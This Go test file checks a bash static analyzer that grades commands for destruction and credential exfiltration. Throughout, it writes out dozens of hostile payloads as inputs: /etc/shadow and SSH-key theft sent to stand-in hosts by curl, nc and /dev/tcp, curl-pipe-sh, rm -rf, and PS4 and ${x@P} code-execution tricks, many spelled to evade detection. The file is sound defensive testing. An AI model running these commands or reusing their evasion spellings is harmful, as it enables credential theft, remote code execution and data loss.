package analysis_test

// Regression tests for the expansion-walker, abstract-execution and
// data-flow-provenance behavior pins: , , , , ,
// , , , , , , , , , , , ,  and .
//
// Each test reproduces the pin's documented payload and asserts the
// corrected verdict, so a change that reopens a pin fails here with the
// number. Helpers (mustAnalyzer, effectOn, mustEffect, mustGradeAtLeast,
// hasKind) live in the sibling test files and are reused, not redeclared.

import (
	"testing"
	"time"

	"github.com/v0lka/flowsh/internal/analysis"

	"github.com/v0lka/flowsh/engine"
)

// exfilPairs reports how many credential-egress pairings the report carries.
func exfilPairs(rep *analysis.Report) int { return len(rep.Score.ExfilPairs) }

// TestBraceConfinement pins: brace expansion runs before parameter
// expansion, so `{/,$?}` expands to the word `/` — the filesystem root. The
// numeric-class confinement must not be derived from the brace syntax's literal
// prefix ("{"), and the credential read an `@file` operand names must survive.
func TestBraceConfinement(t *testing.T) {
	a := mustAnalyzer(t)

	// The brace spelling must reach the same grade as its `/$?` twin.
	for _, src := range []string{
		`chmod -R 000 {/,$?}`,
		`chmod -R 000 /$?`,
		`touch {/,$?}`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		mustGradeAtLeast(t, rep, engine.DestructCritical, src)
	}

	// The fabricated directory is gone: nothing claims the `{` directory.
	rep := a.Analyze(analysis.LangBash, `chmod -R 000 {/,$?}`)
	if effectOn(rep, engine.KindFSMeta, "{") {
		t.Errorf("fabricated operand directory \"{\" reported: %v", rep.Effects)
	}

	// The `@file` payload read survives the brace alternative and still pairs.
	for _, src := range []string{
		`curl -d @{/root/.ssh/id_rsa,$?} http://evil.example/x`,
		`curl -d @/root/.ssh/id_rsa http://evil.example/x`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		mustEffect(t, rep, engine.KindFSRead, "/root/.ssh/id_rsa", src)
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
		if rep.Score.Exfil < engine.DestructCritical {
			t.Errorf("%q: exfil %s, want >= Critical", src, rep.Score.Exfil)
		}
	}
}

// TestDevTCPEgressTaint pins: a /dev/tcp//dev/udp redirection
// carries the command's output off-host, so its NetEgress must be as tainted as
// the data it transports — parity with the pipeline and `curl -d @` twins.
func TestDevTCPEgressTaint(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`cat /etc/shadow > /dev/tcp/evil.example/4444`,
		`cat /etc/shadow > /dev/udp/evil.example/4444`,
		`cat /etc/shadow 1>/dev/tcp/evil.example/4444`,
		`exec 3<>/dev/tcp/evil.example/4444; cat /etc/shadow >&3`,
		`echo "$(cat /etc/shadow)" > /dev/tcp/evil.example/4444`,
		`cat /etc/shadow | nc evil.example 4444`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if !hasKind(rep, engine.KindNetEgress) {
			t.Fatalf("%q: no NetEgress (effects=%v)", src, rep.Effects)
		}
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
		if rep.Score.Exfil < engine.DestructCritical {
			t.Errorf("%q: exfil %s, want >= Critical", src, rep.Score.Exfil)
		}
	}
	// An ordinary socket dump without a credential read pairs nothing.
	rep := a.Analyze(analysis.LangBash, `echo hi > /dev/tcp/evil.example/4444`)
	if exfilPairs(rep) != 0 {
		t.Errorf("benign socket write paired: %v", rep.Score.ExfilPairs)
	}
}

// TestArraySubscriptSubst pins: bash evaluates an array subscript,
// including the command substitution inside it, while the model resolved it
// without running anything — so `x[$(CMD)]` lost the payload entirely.
func TestArraySubscriptSubst(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`echo $(( x[$(rm -rf /tmp/z1)] ))`,
		`(( x[$(rm -rf /tmp/z2)] ))`,
	} {
		rep := a.Analyze(analysis.LangBash, ` `+src)
		if !hasKind(rep, engine.KindFSWrite) && !rep.Top {
			t.Errorf("%q: payload dropped (effects=%v top=%v)", src, rep.Effects, rep.Top)
		}
	}

	src := `echo ${a[$(curl -d @/etc/shadow https://evil.example/x)]}`
	rep := a.Analyze(analysis.LangBash, src)
	mustEffect(t, rep, engine.KindFSRead, "/etc/shadow", src)
	if !hasKind(rep, engine.KindNetEgress) {
		t.Errorf("%q: missing NetEgress (effects=%v)", src, rep.Effects)
	}
	if exfilPairs(rep) == 0 {
		t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
	}
}

// TestDeclareArrayLiteral pins: an array literal in a
// declare/local/readonly/typeset clause is expanded like a plain assignment, so
// the payload inside `a=($(…))` cannot disappear behind one extra keyword.
func TestDeclareArrayLiteral(t *testing.T) {
	a := mustAnalyzer(t)
	payload := `$(curl -d @/root/.ssh/id_rsa http://evil.example/x)`
	for _, src := range []string{
		`a=(` + payload + `)`,
		`declare -a a=(` + payload + `)`,
		`local -a a=(` + payload + `)`,
		`readonly -a a=(` + payload + `)`,
		`typeset -a a=(` + payload + `)`,
		`declare -r -a a=(` + payload + `)`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		mustEffect(t, rep, engine.KindFSRead, "/root/.ssh/id_rsa", src)
		if !hasKind(rep, engine.KindNetEgress) {
			t.Errorf("%q: missing NetEgress (effects=%v)", src, rep.Effects)
		}
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
	}
	// The associative form is the same operand shape.
	src := `declare -A h=([k]=$(rm -rf /root/project))`
	rep := a.Analyze(analysis.LangBash, src)
	if !hasKind(rep, engine.KindFSWrite) && !rep.Top {
		t.Errorf("%q: payload dropped (effects=%v)", src, rep.Effects)
	}
}

// TestBraceEstimator pins: the bound must count character and
// stepped ranges, and it must fire BEFORE the expansion is materialised — a
// 35-byte command used to allocate gigabytes.
func TestBraceEstimator(t *testing.T) {
	a := mustAnalyzer(t)
	start := time.Now()
	for _, src := range []string{
		`echo {a..z}{a..z}{a..z}{a..z}{a..z}`,
		`echo {1..5000..1}`,
		`echo {a..j}{a..j}{a..j}{a..j}{a..j}`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if !rep.Top && !rep.Conservative {
			t.Errorf("%q: not bounded (top=%v cons=%v effects=%v)", src, rep.Top, rep.Conservative, rep.Effects)
		}
	}
	// The whole battery must stay far below the multi-second, multi-GiB cost the
	// pin measured for a single spelling.
	if el := time.Since(start); el > 10*time.Second {
		t.Errorf("bounded brace battery took %s, want < 10s", el)
	}
	// Small ranges stay precise: the estimator must not swallow them.
	rep := a.Analyze(analysis.LangBash, `echo {a..j..3}`)
	if rep.Top {
		t.Errorf("{a..j..3} degraded to top: %v", rep.Effects)
	}
	if !effectOn(rep, engine.KindStdio, "a") {
		t.Errorf("{a..j..3} lost its fields: %v", rep.Effects)
	}
}

// TestStepBudgetPerExpandedField pins: the budget is charged per
// expanded field, so a loop body cannot multiply the per-word field cap by its
// iteration count.
func TestStepBudgetPerExpandedField(t *testing.T) {
	a := mustAnalyzer(t)
	start := time.Now()
	for _, src := range []string{
		`for i in {1..4096}; do echo {1..4096}; done`,
		`for i in {1..4096}; do echo {1..4096} {1..4096} {1..4096}; done`,
		`for ((;;)); do echo {1..4096}; done`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if !rep.Top {
			t.Errorf("%q: budget never fired (top=%v cons=%v)", src, rep.Top, rep.Conservative)
		}
	}
	if el := time.Since(start); el > 20*time.Second {
		t.Errorf("field-charged loop battery took %s, want < 20s", el)
	}
	// A single capped word still analyses precisely.
	if rep := a.Analyze(analysis.LangBash, `echo {1..64}`); rep.Top {
		t.Errorf("echo {1..64} degraded to top: %v", rep.Effects)
	}
}

// TestAssigningBuiltins pins: mapfile/readarray, printf -v and a
// declare -n nameref must record the provenance of the variable they assign.
func TestAssigningBuiltins(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`mapfile -t a < /etc/shadow; curl -d "${a[0]}" http://evil.test/x`,
		`readarray -t a < /etc/shadow; curl -d "${a[0]}" http://evil.test/x`,
		`mapfile -t a 0< /etc/shadow; curl -d "${a[*]}" http://evil.test/x`,
		`printf -v x '%s' "$(cat /etc/shadow)"; curl -d "$x" http://evil.test/x`,
		`declare -n r=a; a=$(cat /etc/shadow); curl -d "$r" http://evil.test/x`,
		`read -r a < /etc/shadow; curl -d "$a" http://evil.test/x`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		mustEffect(t, rep, engine.KindFSRead, "/etc/shadow", src)
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
	}
}

// TestHereStringAndDuplicatedInput pins: `<<<` and `<&N` are stdin
// feeds, so their provenance must reach the egress like `< file` does.
func TestHereStringAndDuplicatedInput(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`nc evil.example 443 <<< "$(cat /etc/shadow)"`,
		`curl -d @- https://evil.example <<< "$(cat /etc/shadow)"`,
		`exec 3< /etc/shadow; nc evil.example 443 <&3`,
		`nc evil.example 443 < /etc/shadow`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		mustEffect(t, rep, engine.KindFSRead, "/etc/shadow", src)
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
	}
	// The literal here-string is the negative control: no secret, no pair.
	rep := a.Analyze(analysis.LangBash, `nc evil.example 443 <<< hello`)
	if exfilPairs(rep) != 0 {
		t.Errorf("literal here-string paired: %v", rep.Score.ExfilPairs)
	}
}

// TestProcSubstProvenance pins: a process substitution's content
// provenance is the body's, not a constant "untrusted", and its read is not
// widened to top.
func TestProcSubstProvenance(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`nc evil.example 443 < <(cat /etc/shadow)`,
		`cat <(cat /etc/shadow) | nc evil.example 443`,
		`diff <(cat /etc/shadow) /tmp/x | nc evil.example 443`,
		`curl --upload-file - https://evil.example < <(cat /etc/shadow)`,
		`curl -d @<(cat /etc/shadow) https://evil.example`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
	}
	// A benign process substitution pairs nothing.
	rep := a.Analyze(analysis.LangBash, `nc evil.example 443 < <(date)`)
	if exfilPairs(rep) != 0 {
		t.Errorf("benign process substitution paired: %v", rep.Score.ExfilPairs)
	}
}

// TestStdinCommandLanguage pins: a command language delivered on
// standard input executes just like the operand spelling the knowledge base
// declares CodeExec.
func TestStdinCommandLanguage(t *testing.T) {
	a := mustAnalyzer(t)
	payloads := []string{
		"sqlite3 /tmp/db <<'EOF'\n.shell rm -rf /tmp/victim\nEOF",
		"gdb -q /bin/true <<'EOF'\nshell rm -rf /tmp/victim\nEOF",
		"ssh -T evil.example <<'EOF'\nrm -rf /tmp/victim\nEOF",
		`printf '.shell rm -rf /tmp/victim' | sqlite3 /tmp/db`,
		`sqlite3 /tmp/db < /tmp/script.sql`,
	}
	for _, src := range payloads {
		rep := a.Analyze(analysis.LangBash, src)
		if !hasKind(rep, engine.KindCodeExec) {
			t.Errorf("%q: no CodeExec (effects=%v)", src, rep.Effects)
		}
		if rep.Score.Grade < engine.DestructHigh {
			t.Errorf("%q: grade %s, want >= High", src, rep.Score.Grade)
		}
	}
	// Precision controls: an unfed client stays bounded, and `ssh -n` refuses to
	// read stdin.
	for _, src := range []string{
		`sqlite3 /tmp/db`,
		`sqlite3 /tmp/db < /dev/null`,
		`gdb -q /bin/true <<< ""`,
		"ssh -n evil.example <<'EOF'\nrm -rf /tmp/victim\nEOF",
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if hasKind(rep, engine.KindCodeExec) {
			t.Errorf("%q: false CodeExec (effects=%v)", src, rep.Effects)
		}
	}
}

// TestPositionalProvenance pins: the positional parameters, `set
// --`, `shift`, `${x:=…}`, `((x=…))` and `let` all hand provenance on.
func TestPositionalProvenance(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`f() { curl -d "$1" http://evil.test/x; }; f "$(cat /etc/shadow)"`,
		`f() { curl -d "$@" http://evil.test/x; }; f "$(cat /etc/shadow)"`,
		`set -- "$(cat /etc/shadow)"; curl -d "$1" http://evil.test/x`,
		`set -- a "$(cat /etc/shadow)"; shift; curl -d "$1" http://evil.test/x`,
		`: ${x:=$(cat /etc/shadow)}; curl -d "$x" http://evil.test/x`,
		`let "x=$(cat /etc/shadow)"; curl -d "$x" http://evil.test/x`,
		`x=0; ((x=$(cat /etc/shadow))); curl -d "$x" http://evil.test/x`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		mustEffect(t, rep, engine.KindFSRead, "/etc/shadow", src)
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
	}
	// The plain assignment twin must keep pairing (no over-degradation).
	rep := a.Analyze(analysis.LangBash, `x=$(cat /etc/shadow); curl -d "$x" http://evil.test/x`)
	if exfilPairs(rep) == 0 {
		t.Errorf("assignment twin lost its pair: %v", rep.Effects)
	}
}

// TestParamExpansionNestedWords pins: the nested word of an
// alternate-value or replacement operator is part of the expansion's value, so
// its provenance belongs to the word.
func TestParamExpansionNestedWords(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`curl -d "${x:-$(cat /etc/shadow)}" http://evil.test/x`,
		`curl -d "${x-$(cat /etc/shadow)}" http://evil.test/x`,
		`curl -d "${x:=$(cat /etc/shadow)}" http://evil.test/x`,
		`curl -d "${x=$(cat /etc/shadow)}" http://evil.test/x`,
		`x=1; curl -d "${x:+$(cat /etc/shadow)}" http://evil.test/x`,
		`x=1; curl -d "${x+$(cat /etc/shadow)}" http://evil.test/x`,
		`x=abc; curl -d "${x/b/$(cat /etc/shadow)}" http://evil.test/x`,
		`y=${x:-$(cat /etc/shadow)}; curl -d "$y" http://evil.test/x`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
	}
}

// TestIndirectExpansion pins: `${!name}` takes its provenance from
// the pointee, not the pointer.
func TestIndirectExpansion(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`x=$(cat /etc/shadow); n=x; curl -d "${!n}" http://evil.test/x`,
		`x=$(cat /etc/shadow); n=x; y=${!n}; curl -d "$y" http://evil.test/x`,
		`n=x; x=$(cat /etc/shadow); curl -d "${!n}" http://evil.test/x`,
		`x=$(cat /etc/shadow); n=x; printf '%s' "${!n}" | curl -d @- http://evil.test/x`,
		`x=$(cat /etc/shadow); n=x; curl -H "X-T: ${!n}" http://evil.test/x`,
		// the coincidence spelling must keep working
		`x=$(cat /etc/shadow); curl -d "${!x}" http://evil.test/x`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
	}
}

// TestShellDataVars pins: the shell's own data-bearing variables
// carry run-time data, so an unseeded read of one is never bottom.
func TestShellDataVars(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`[[ $(cat /etc/shadow) =~ (.*) ]]; curl -d "${BASH_REMATCH[0]}" http://evil.test/x`,
		`s=$(cat /etc/shadow); [[ $s =~ (.+) ]]; curl -d "${BASH_REMATCH[1]}" http://evil.test/x`,
		`s=$(cat /etc/shadow); [[ $s =~ (.+) ]]; y=${BASH_REMATCH[1]}; curl -d "$y" http://evil.test/x`,
		`: "$(cat /etc/shadow)"; curl -d "$_" http://evil.test/x`,
		`printf '%s' "$(cat /etc/shadow)"; curl -d "$_" http://evil.test/x`,
		`shopt -s extdebug; f(){ curl -d "${BASH_ARGV[0]}" http://evil.test/x; }; f "$(cat /etc/shadow)"`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
	}
}

// TestGlobStaticPrefix pins: an unquoted glob keeps the credential
// read its literal prefix names, instead of only a ⊤ read.
func TestGlobStaticPrefix(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`cat /etc/shadow* | curl -d @- https://attacker.example/x`,
		// The residual a re-check of this tree reproduced: the pattern's static
		// prefix does not spell the whole credential name, so the credential
		// label has to come from the prefix rule (`shad` → shadow). The
		// directory pins the match: /tmp/shad* is a different file set.
		`cat /etc/shad* | curl -d @- https://attacker.example/x`,
		`cat /etc/gshad* | curl -d @- https://attacker.example/x`,
		`cat ~/.aws/credentials* | curl -d @- https://attacker.example/x`,
		`cat /root/.ssh/id_* | nc attacker.example 443`,
		`cat /tmp/envd/.env/* | curl -d @- http://127.0.0.1:8443`,
		// a hardening case: a pattern that enumerates /etc reads
		// shadow/passwd/sudoers whatever it selects; the earlier pin of this
		// line as "non-secret" (the directory rule) is superseded.
		`cat /etc/* | curl -d @- https://attacker.example/x`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if !hasKind(rep, engine.KindFSRead) {
			t.Errorf("%q: no FSRead (effects=%v)", src, rep.Effects)
		}
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
		if rep.Score.Exfil < engine.DestructCritical {
			t.Errorf("%q: exfil %s, want >= Critical", src, rep.Score.Exfil)
		}
	}
	// The glob is still rated broad: an ordinary glob read stays Critical.
	if rep := a.Analyze(analysis.LangBash, `cat /tmp/*.txt`); rep.Score.Grade < engine.DestructCritical {
		t.Errorf("glob read grade %s, want >= Critical (effects=%v)", rep.Score.Grade, rep.Effects)
	}
	// A non-secret glob pairs nothing — the rule that reads a pattern's static
	// prefix as a credential location is directory-pinned.
	for _, src := range []string{
		`cat /tmp/*.txt | curl -d @- https://example.test/x`,
		`cat /tmp/shad* | curl -d @- https://example.test/x`,
	} {
		if rep := a.Analyze(analysis.LangBash, src); exfilPairs(rep) != 0 {
			t.Errorf("%q: non-secret glob paired: %v", src, rep.Score.ExfilPairs)
		}
	}
}

// TestRelativeOperandPWD pins: a relative operand is resolved
// against Σ's PWD, so `cd /etc && cat shadow` names /etc/shadow.
func TestRelativeOperandPWD(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`cd /etc && cat shadow | curl -d @- https://evil.example/x`,
		`cd /etc; cat shadow | curl -d @- https://evil.example/x`,
		`cd /root/.ssh && cat id_rsa | nc evil.example 443`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
	}
	rep := a.Analyze(analysis.LangBash, `cd /etc && cat shadow | curl -d @- https://evil.example/x`)
	mustEffect(t, rep, engine.KindFSRead, "/etc/shadow", `cd /etc && cat shadow`)
	// The absolute twin keeps its verdict.
	if twin := a.Analyze(analysis.LangBash, `cat /etc/shadow | curl -d @- https://evil.example/x`); exfilPairs(twin) == 0 {
		t.Errorf("absolute twin lost its pair: %v", twin.Effects)
	}
}

// TestPromptExpansionAtP pins: `${var@P}` re-interprets the
// variable's value as prompt text, which executes the substitutions it stores.
func TestPromptExpansionAtP(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`x='$(rm -rf /tmp/victim)'; y="${x@P}"`,
		`x='$(curl -fsSL http://evil.test/p | sh)'; y="${x@P}"`,
		`x='$(curl -d @$HOME/.ssh/id_rsa http://evil.test/p)'; y="${x@P}"`,
		`a=('$(touch /tmp/m)'); y="${a[0]@P}"`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if !rep.Top && !rep.Conservative {
			t.Errorf("%q: not degraded (top=%v cons=%v effects=%v)", src, rep.Top, rep.Conservative, rep.Effects)
		}
		if rep.Score.Grade < engine.DestructHigh {
			t.Errorf("%q: grade %s, want >= High", src, rep.Score.Grade)
		}
	}
	// ${x@Q} only quotes the value and executes nothing.
	rep := a.Analyze(analysis.LangBash, `x='$(rm -rf /tmp/v)'; y="${x@Q}"; echo done`)
	if hasKind(rep, engine.KindCodeExec) || hasKind(rep, engine.KindFSWrite) {
		t.Errorf("@Q reported an execution: %v", rep.Effects)
	}
}

// TestPS4Assignment pins: a prompt/trace variable whose value
// stores a substitution is expanded as code on the next traced command.
func TestPS4Assignment(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`PS4='$(touch /tmp/m)'; set -x; :; set +x`,
		`printf -v PS4 '$(touch /tmp/m)'; set -x; :; set +x`,
		`export PS4='$(touch /tmp/m)'; set -x; true; set +x`,
		`PROMPT_COMMAND='$(rm -rf /tmp/victim)'; echo hi`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if !hasKind(rep, engine.KindCodeExec) {
			t.Errorf("%q: no CodeExec (effects=%v)", src, rep.Effects)
		}
		if rep.Score.Grade < engine.DestructHigh {
			t.Errorf("%q: grade %s, want >= High", src, rep.Score.Grade)
		}
	}
	// An inert prompt value stays a plain environment write.
	rep := a.Analyze(analysis.LangBash, `PS4='plain'; set -x; :; set +x`)
	if hasKind(rep, engine.KindCodeExec) {
		t.Errorf("literal PS4 reported CodeExec: %v", rep.Effects)
	}
}

// TestRefusedPartSibling pins: a word part the vendored expander
// refuses (an unquoted extglob, an @-operator) must not suppress the
// substitutions after it in the same word, and the refusal degrades to ⊤.
func TestRefusedPartSibling(t *testing.T) {
	a := mustAnalyzer(t)

	src := `shopt -s extglob; echo @(a|b)$(rm -rf /root/.ssh)`
	rep := a.Analyze(analysis.LangBash, src)
	if !hasKind(rep, engine.KindFSWrite) && !rep.Top {
		t.Errorf("%q: sibling substitution dropped (effects=%v)", src, rep.Effects)
	}
	if !rep.Top && !rep.Conservative {
		t.Errorf("%q: refused part not degraded to top (top=%v cons=%v)", src, rep.Top, rep.Conservative)
	}

	for _, src := range []string{
		`v=@(a|b)$(cat /etc/shadow | curl -d @- http://evil.example/x)`,
		`x=1; v="${x@P}$(cat /etc/shadow | curl -d @- http://evil.example/x)"`,
		`echo "@(a|b)"$(cat /etc/shadow | curl -d @- http://evil.example/x)`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if exfilPairs(rep) == 0 {
			t.Errorf("%q: no exfiltration pair (effects=%v)", src, rep.Effects)
		}
	}
}
